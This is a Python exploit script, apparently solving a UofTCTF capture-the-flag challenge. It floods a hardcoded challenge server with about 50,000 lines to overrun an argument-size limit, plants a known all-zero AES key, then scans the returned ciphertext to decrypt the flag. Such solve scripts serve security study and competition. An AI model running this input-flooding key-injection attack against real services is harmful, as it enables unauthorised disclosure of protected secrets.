#!/usr/bin/env python3
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import socket
import sys

my_key_hex = "00000000000000000000000000000000"
my_key = bytes.fromhex(my_key_hex)
marker = "FLAGHERE"

print("[*] Connecting...")
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("34.86.4.154", 5000))
s.settimeout(60)

data = b""
while b"EOF" not in data:
    data += s.recv(1024)
print("[*] Connected")

lines = []
lines.append("")  # Separate from real key

# Need to exceed ARG_MAX (~128KB on Linux)
# Use longer lines to reach the limit faster
# Put keys at regular intervals

num_lines = 50000  # Should be way more than enough
key_interval = 1000

for i in range(num_lines):
    if i > 0 and i % key_interval == 0:
        lines.append(my_key_hex)  # 32 chars
        lines.append(marker)
    else:
        # Long line to fill buffer faster
        lines.append("Z" * 64)

# Final key right before flag
lines.append(my_key_hex)
lines.append("FINALMARKER")
lines.append("EOF")

payload = "\n".join(lines) + "\n"
print(f"[*] Sending {len(lines)} lines, ~{len(payload)/1024:.0f}KB...")
s.sendall(payload.encode())

data = b""
while True:
    try:
        chunk = s.recv(16384)
        if not chunk:
            break
        data += chunk
    except:
        break
s.close()

output = data.decode()
print(f"[*] Received {len(output)} bytes")

# Find the ciphertext line
ct_hex = None
for line in output.split("\n"):
    line = line.strip()
    if line and len(line) > 100 and all(c in '0123456789abcdef' for c in line):
        ct_hex = line
        break

if not ct_hex:
    print("[-] No ciphertext found")
    print("Last 500 chars:", output[-500:])
    sys.exit(1)

print(f"[*] Ciphertext: {len(ct_hex)} hex chars = {len(ct_hex)//2} bytes")

ct_bytes = bytes.fromhex(ct_hex)

# Scan for decryptable content
print("[*] Scanning for flag...")

for offset in range(0, len(ct_bytes) - 32, 16):
    iv = ct_bytes[offset:offset+16]

    for ct_len in range(16, min(512, len(ct_bytes) - offset - 16) + 1, 16):
        ct = ct_bytes[offset+16:offset+16+ct_len]

        try:
            cipher = AES.new(my_key, AES.MODE_CBC, iv)
            pt = unpad(cipher.decrypt(ct), AES.block_size)
            pt_str = pt.decode(errors='replace')

            if marker in pt_str or "FINALMARKER" in pt_str:
                print(f"\n[+] Found our marker at offset {offset}!")
                print(f"Plaintext: {pt_str}")
                if "uoftctf" in pt_str.lower():
                    print("\n[+] FLAG FOUND!")

            if "uoftctf" in pt_str.lower():
                print(f"\n[+] FLAG at offset {offset}: {pt_str}")
        except:
            pass

print("[*] Done")
